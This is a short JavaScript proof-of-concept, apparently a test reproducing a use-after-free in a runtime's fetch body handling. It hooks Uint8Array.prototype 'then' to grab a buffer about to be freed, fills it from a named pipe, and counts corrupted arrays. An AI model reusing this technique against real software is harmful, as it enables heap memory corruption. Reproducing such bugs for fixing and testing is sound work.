// A program that observes a prototype can get hold of bytes that are about to be freed, and lend them to a thread.
import { execFileSync } from "node:child_process";
import { openSync, read, writeSync } from "node:fs";
import { checkpoint, serve, show } from "./common.js";

const SIZE = 30000;
execFileSync("mkfifo", ["pipe"]);
const fd = openSync("pipe", "r+");
let reading;
Object.defineProperty(Uint8Array.prototype, "then", {
  get() {
    if (this.length === SIZE) reading ??= new Promise(resolve => read(fd, this, 0, SIZE, null, resolve));
  },
});
using server = serve({ fetch: async request => new Response((await request.body.text()).length) });
checkpoint();
show(await (await fetch(server.url, { method: "POST", body: "a".repeat(SIZE) })).text());
const others = Array.from({ length: 200 }, () => new Uint8Array(SIZE).fill(1));
(writeSync(fd, "X".repeat(4096)), await reading);
show("overwritten", others.filter(bytes => bytes.includes(88)).length);
